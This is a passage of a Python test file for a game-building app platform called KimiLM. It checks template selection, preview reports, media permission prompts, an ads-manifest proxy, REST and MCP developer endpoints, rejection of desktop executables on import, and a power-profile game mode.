    assert a.pick_template("tower defence with three kinds of towers") == "tower"
    assert a.pick_template("a kart racing game", "3D") == "racer"
    assert a.pick_template("a space shooter with waves") == "shooter"
    assert a.pick_template("a zombie shooter", "3D") == "arena3d"
    assert a.pick_template("something fun") == "shooter"
    kinds = {t["kind"] for t in json.loads((apps_mod.LIB / "kimi-game" / "templates" / "index.json").read_text())}
    assert c.get("/api/devapi").status_code == 200
    assert kinds == {"paddle", "shooter", "platformer", "racer", "maze", "board", "tower", "sports", "arena3d"}
    for k in kinds:                                            # every template passes KimiLM's own checks
        d = tmp_path / k
        d.mkdir()
        shutil.copy(apps_mod.LIB / "kimi-game" / "templates" / f"{k}.html", d / "index.html")
        problems, _ = apps_mod.check_files(d, "game")
        assert not problems, (k, problems)
    # the builder's prompt carries the engine's reference, byte for byte
    prompt = (ENGINE / "builtin" / "harnesses" / "app-builder" / "prompt.md").read_text(encoding="utf-8")
    assert (apps_mod.LIB / "kimi-game" / "REFERENCE.md").read_text(encoding="utf-8").strip() in prompt
    assert "game_template" in prompt


def test_the_preview_reads_the_engines_report():
    rep = {"frames": 1, "frames_after": 30, "canvases": [[800, 600, "2d"]], "text_length": 10, "changed": True,
           "engine": {"version": "0.4.0", "entities": 5, "tags": {"enemy": {"count": 3, "moved": 0}}, "collisionsPerSec": 0,
                      "frameMs": 16, "warnings": ["3 enemy, none moved", "the player never collided with anything"], "errors": []}}
    problems, notes = app_preview.summary({"hello": True, "report": rep}, "game")
    assert any("none moved" in p for p in problems)
    assert any("never collided" in n for n in notes) and any("kimi/game 0.4.0" in n for n in notes)
    problems, notes = app_preview.summary({"hello": True, "report": {**rep, "engine": None}}, "game")
    assert any("does not use kimi/game" in n for n in notes)


def test_apps_ask_before_making_pictures_and_music(engine):
    c = engine["client"]
    app_id = c.get("/api/apps").json()["apps"][0]["id"]
    r = c.post(f"/api/apps/{app_id}/media", json={"kind": "image", "prompt": "a red bus"})
    assert r.status_code == 400 and "may not make pictures" in r.json()["error"]
    r = c.post(f"/api/apps/{app_id}/media", json={"kind": "image", "prompt": "a red bus", "once": True})
    assert r.status_code == 400 and "No image model" in r.json()["error"]


def test_the_games_adverts_are_read_for_them(engine):
    """2.43.0: apps have no network, so KimiLM reads kimi-game's adverts manifest for them: the manifest as it is
    (the game checks its signature itself), and only the pictures that sit beside it."""
    c = engine["client"]
    r = c.get("/api/app-ads")
    assert r.status_code == 200, r.text
    out = r.json()
    assert json.loads(out["text"])["campaigns"][0]["id"] == "acme" and out["sig"] == "" and out["cached"] is False
    # 2.44.0: what an advertiser chose (placements, a region, a team) goes through untouched: the game decides, on the
    # device, who sees what; KimiLM adds nothing about the person and looks nothing up
    first = json.loads(out["text"])["campaigns"][0]
    assert first["placements"] == ["board", "car.wing"] and first["target"]["regions"] == ["east-africa"] and first["team"]["name"] == "Acme Racing"
    assert list(out["images"]) == ["creatives/acme-board.png"]            # not ../outside.png, not another site's
    assert out["images"]["creatives/acme-board.png"].startswith("data:image/png;base64,")
    # the SDK has the call, the preview answers it without fetching, and the frame still has no network of its own
    assert 'ads: { get: () => call("ads.get") }' in (apps_mod.EXAMPLES / "kimi.js").read_text(encoding="utf-8")
    assert '"ads.get"' in (apps_mod.EXAMPLES / "preview.js").read_text(encoding="utf-8")
    assert "connect-src 'self'" in apps_mod.Apps.frame_policy("") and "githubusercontent" not in apps_mod.Apps.frame_policy("")


def test_developer_endpoints_offer_the_engine_over_rest_and_mcp(engine):
    import asyncio
    c = engine["client"]
    info = c.get("/api/devapi").json()
    assert info["running"] and info["mcp_url"].endswith(f":{engine['dev_port']}/mcp") and info["key"].startswith("kimilm_")
    assert {"game_engine_reference", "create_game", "save_app"} <= set(info["tools"])
    base = f"http://127.0.0.1:{engine['dev_port']}"
    dev = httpx.Client(base_url=base, headers={"Authorization": f"Bearer {info['key']}"}, timeout=120, trust_env=False)
    assert httpx.get(base + "/v1", trust_env=False).status_code == 401                 # the key is needed
    listing = dev.get("/v1").json()
    assert any(t["name"] == "write_app_file" and t["arguments"]["required"] == ["app_id", "path", "content"] for t in listing["tools"])
    r0 = dev.post("/v1/game_engine_reference"); assert "kimi/game reference" in r0.json().get("result", ""), r0.text[:500]
    made = dev.post("/v1/create_game", json={"name": "Dev Pong", "about": "pong against the computer"}).json()["result"]
    app_id = made["app"]["id"]
    assert made["template"] == "paddle" and "index.html" in made["files"]
    page = dev.post("/v1/read_app_file", json={"app_id": app_id}).json()["result"]
    assert 'from "kimi/game"' in page
    dev.post("/v1/write_app_file", json={"app_id": app_id, "path": "index.html", "content": page.replace("PADDLE DUEL", "DEV PONG")})
    assert dev.post("/v1/check_app", json={"app_id": app_id}).json()["result"]["ok"]
    saved = dev.post("/v1/save_app", json={"app_id": app_id, "notes": "from an IDE"}).json()["result"]
    assert saved["version"] == 1
    assert dev.post("/v1/app_status", json={"app_id": app_id}).json()["result"]["versions"] == [1]
    assert dev.post("/v1/get_game_template", json={"kind": "nope"}).status_code == 400

    async def over_mcp():
        from fastmcp import Client
        from fastmcp.client.transports import StreamableHttpTransport
        t = StreamableHttpTransport(base + "/mcp", headers={"Authorization": f"Bearer {info['key']}"})
        async with Client(t) as mc:
            names = {x.name for x in await mc.list_tools()}
            got = await mc.call_tool("list_game_templates", {})
            return names, got
    names, got = asyncio.run(over_mcp())
    assert {"create_game", "write_app_file", "preview_app", "build_game_with_kimilm"} <= names
    assert "board" in str(got.content if hasattr(got, "content") else got)



def test_a_desktop_program_is_told_apart_from_an_app(engine):
    c = engine["client"]
    import gzip
    for data in (gzip.compress(b"x" * 100), b"MZ" + b"\0" * 300):
        r = c.post("/api/apps/import", files={"file": ("sundown-city-0.2.0-linux-x64.tar.gz", data)})
        assert r.status_code == 400 and "desktop program" in r.json()["error"], r.text
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("Sundown City.exe", b"MZ")
        z.writestr("resources/app.asar", b"x")
    r = c.post("/api/apps/import", files={"file": ("sundown-city-win.zip", buf.getvalue())})
    assert r.status_code == 400 and "desktop program" in r.json()["error"]



def test_game_mode_favours_a_game_in_front_and_puts_everything_back(tmp_path, monkeypatch):
    import asyncio
    from kimilm.gamemode import GameMode
    log = tmp_path / "calls.txt"
    bin_ = tmp_path / "bin"
    bin_.mkdir()
    for name, out in (("powerprofilesctl", "balanced"), ("gsettings", "true")):
        f = bin_ / name
        f.write_text(f'#!/bin/sh\necho "{name} $*" >> "{log}"\n[ "$1" = get ] && echo {out}\nexit 0\n')
        f.chmod(0o755)
    monkeypatch.setenv("PATH", str(bin_) + os.pathsep + os.environ.get("PATH", ""))
    monkeypatch.setenv("DBUS_SESSION_BUS_ADDRESS", "unix:path=/dev/null")
    monkeypatch.setattr(sys, "platform", "linux")

    class Fake:
        class db:
            @staticmethod
            def setting(k, d=None): return d
        class paths:
            data = tmp_path
        logs = []
        def log(self, t): self.logs.append(t)
    gm = GameMode(Fake())

    async def go():
        await gm.game("snake", True)
        await gm.game("pong", True)                       # two games: still on, nothing done twice
        on = gm.status()
        await gm.game("snake", False)
        mid = gm.status()["on"]
        await gm.game("pong", False)
        return on, mid, gm.status()
    on, mid, off = asyncio.run(go())
    assert on["on"] and on["saved"] == {"profile": "balanced", "banners": "true"} and mid and not off["on"]
    calls = log.read_text().splitlines()
    assert "powerprofilesctl set performance" in calls and calls[-2:] == ["powerprofilesctl set balanced",
           "gsettings set org.gnome.desktop.notifications show-banners true"]
    assert not (tmp_path / "game-mode.json").exists()
